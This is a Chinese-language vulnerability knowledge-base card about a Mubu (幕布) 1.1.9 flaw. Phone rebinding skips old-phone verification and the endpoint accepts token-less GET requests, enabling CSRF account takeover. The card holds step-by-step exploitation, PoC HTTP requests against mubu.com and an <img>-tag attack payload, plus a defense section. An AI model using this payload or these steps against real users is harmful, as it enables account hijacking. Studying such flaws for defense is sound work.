---
id: web-generic-auth-phone-bind-without-old-phone-verify-csrf-takeover
title: 幕布 换绑手机号缺少原手机号验证：send_bind_phone_code 向新手机发码 + bind_phone 仅凭新码即可绑定，配合无 Token 的 GET CSRF 可接管账号
type: scenario
domain: web
path: web/generic/auth
technique: phone-bind-missing-old-phone-verification-csrf-account-takeover
tags:
- web
- auth
- csrf
- phone
- sms
- account-takeover
- logic-flaw
cve: []
affected_versions: 1.1.9
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1330
  verified_at: '2026-12-16T19:37:32+08:00'
  notes: 已对照原文全文与截图核对：正常流程弹验证原手机号、实际仅 POST /api/reg/send_bind_phone_code 发新号验证码再 POST /api/reg/bind_phone(phone+code=281633 返回 code:0) 即绑定成功；GET /api/reg/bind_phone?phone=...&code=... 返回 code:5 验证码错误（服务端正常解析）与截图一致；解绑微信 /api/user/unbind?type=wx&validateUnique=true 无需二次验证的附注亦与截图一致。无 sources/source_url 字段，domain 与 path 首段一致，未含赛事名；原文 1.1.9 版本声明保留。
url: /docs/web/generic/auth/web-generic-auth-phone-bind-without-old-phone-verify-csrf-takeover/
draft: false
kb_aliases:
- 换绑手机号 绕过原手机号验证
- bind_phone 无原手机校验
- 绑定新手机号 CSRF 账号接管
- 短信验证码绑定 账号接管
- 幕布 账号接管
- SMS bind phone csrf
---

## 一句话结论

修改手机号的 UI 正常流程要求“验证原手机号”的验证码，但后端 `/api/reg/bind_phone` 只校验新手机号收到的验证码（由 `/api/reg/send_bind_phone_code` 向新号码下发），不校验原手机号；且接口无 CSRF token、还接受 GET。攻击者对自己的手机号索取验证码后，构造跨站 GET 请求让已登录受害者访问，即可把受害者账号绑到攻击者手机号，随后用该手机号登录/找回密码接管账号。

## 原理

- **正常流程**：账号设置 → 登录设置 → 手机号码“修改手机”，会弹出“验证原手机号”对话框（输入原手机号收到的验证码 + 获取验证码按钮）。视觉上给人“换绑需要原手机验证”的预期。
- **实际请求只有两步**：抓包可见改绑时先 `POST /api/reg/send_bind_phone_code`（参数为要绑定的新手机号），再 `POST /api/reg/bind_phone`（`phone=<新手机号>&code=<验证码>`）。整个请求中没有原手机号、原手机验证码，也不依赖之前的“验证原手机号”步骤状态；用新号码收到的验证码直接绑定成功（刷新设置页手机号已变）。
- **缺失的是 re-auth**：手机号是账号核心凭据（可凭短信登录/找回密码），修改它应要求对当前持凭据做二次认证（原手机号验证码/密码）。后端只验证“新号码归属”，未验证“你是原账号主人”。
- **CSRF 面**：两个接口都不带 CSRF token，且 GET 与 POST 一样被服务端正常解析（`GET /api/reg/bind_phone?phone=...&code=...` 返回“验证码错误”这类业务响应，说明请求已进入业务处理）。
- **完整链**：① 攻击者用自己手机号调用 send_bind_phone_code，拿到验证码；② 构造 `GET https://mubu.com/api/reg/bind_phone?phone=<攻击者手机号>&code=<验证码>`，用自动提交页面/图片/跳转让已登录受害者访问（受害者浏览器自动带 Cookie）；③ 受害者账号绑定到攻击者手机号；④ 攻击者用该手机号短信登录或找回密码，接管账号。
- **边界**：需要受害者处于登录状态并访问攻击页（浏览器 SameSite 默认 Lax 时顶级 GET 导航会带 Cookie）；绑定成功还取决于验证码与手机号对应且在有效期内；原文未说明发送接口是否有频率限制。

## 触发条件

- 站点手机号换绑/绑定接口仅验证新手机号验证码，不验证原手机号/密码。
- 接口无 CSRF token 且接受 GET（或可跨站自动提交的 POST 表单）。
- 受害者已登录；攻击者能收到其手机号的短信验证码。
- 知道绑定接口的准确参数名（示例：phone、code）。

## 利用步骤

1. 注册账号，进入设置 → 登录设置 → 点击“修改手机”，确认正常 UI 会弹“验证原手机号”对话框。
2. 抓包走完换绑：先 `POST /api/reg/send_bind_phone_code`（phone=新号码），再 `POST /api/reg/bind_phone`（phone=新号码&code=短信验证码）。
3. 复核：bind_phone 请求里没有原手机号验证字段，直接发该请求（不先做原手机验证）也成功 → 确认缺原手机校验。
4. 改方法验证：把 bind_phone 改为 `GET /api/reg/bind_phone?phone=...&code=...`，服务端正常解析（可先填错验证码确认进入业务响应）。
5. 攻击准备：攻击者用自己手机号调用 send_bind_phone_code，拿到验证码。
6. 构造自动提交页面（或复制链接诱导点击）：`<img src="https://mubu.com/api/reg/bind_phone?phone=攻击者手机号&code=验证码">` 或 GET 表单。
7. 已登录受害者访问该页 → 账号手机号被换成攻击者号码。
8. 攻击者用该手机号通过短信验证码登录（或走找回密码重置口令）→ 完全接管账号。

## PoC

```http
POST /api/reg/send_bind_phone_code HTTP/1.1
Host: mubu.com
Content-Type: application/x-www-form-urlencoded

phone=15xxxxxxx
```

```http
POST /api/reg/bind_phone HTTP/1.1
Host: mubu.com
Content-Type: application/x-www-form-urlencoded

phone=15xxxxxxx&code=281633

HTTP/1.1 200
{"code":0,"msg":null,"data":null}
```

GET CSRF 触发（返回业务响应，如验证码错误时 `{"code":5,"msg":"验证码错误","data":null}`）：

```text
GET /api/reg/bind_phone?phone=15xxxxxxx&code=281633 HTTP/1.1
Host: mubu.com
```

攻击页示意：

```html
<img src="https://mubu.com/api/reg/bind_phone?phone=15xxxxxxx&code=281633">
```

## 变体与关联

- 关联：[[web-generic-auth-phone-rebind-response-tamper-step-skip]]（改绑多步流程：改响应或跳步骤绕过原手机校验）。
- 关联：[[web-generic-auth-phone-bind-username-parameter-account-takeover]]（绑定接口信任 username 参数绑定任意账号）。
- 关联：[[web-generic-auth-sms-code-not-bound-phone-register-reset-swap]]、[[web-generic-auth-wechat-bind-url-idor-account-takeover]]（短信/社交绑定类账号接管）。
- 同文 CSRF 面：该站修改/添加类接口普遍无 token 且 POST 改 GET 可发（见 CSRF 卡），本链用 GET CSRF 即可完成。
- 同文次要实例：解绑微信 `/api/user/unbind?type=wx&validateUnique=true` 也无需社交平台二次验证，可直接 `GET` 调用解绑；绑定微信依赖 `state` 参数，需先有 XSS 窃取/构造 state 才能绑定。
- 变体（有 CSRF token 时）：可借站内 XSS 发同源请求（同文 XSS 可作为发请求通道），或改参数类型/JSON body 绕过 token 校验。
- 变体（多步换绑）：若流程分“校验原手机 → 发新码 → 提交”，直接调用“发新码/提交”步骤尝试跳步。

## 检测与防御

- 服务端：修改手机号/邮箱前必须向旧手机号/旧邮箱或密码发二次验证并校验；验证码绑定会话与目标号码；bind_phone 只接受 POST，加 CSRF token、SameSite=Lax/Strict 与 Origin/Referer 校验。
- 风控：同一手机号/设备/账号频繁触发 send_bind_phone_code、不同账号绑定到同一手机号、新绑定后立即登录改密等行为告警。
- 用户侧：绑定关系变更站内信/邮件/短信通知原手机号，异常可申诉冻结。
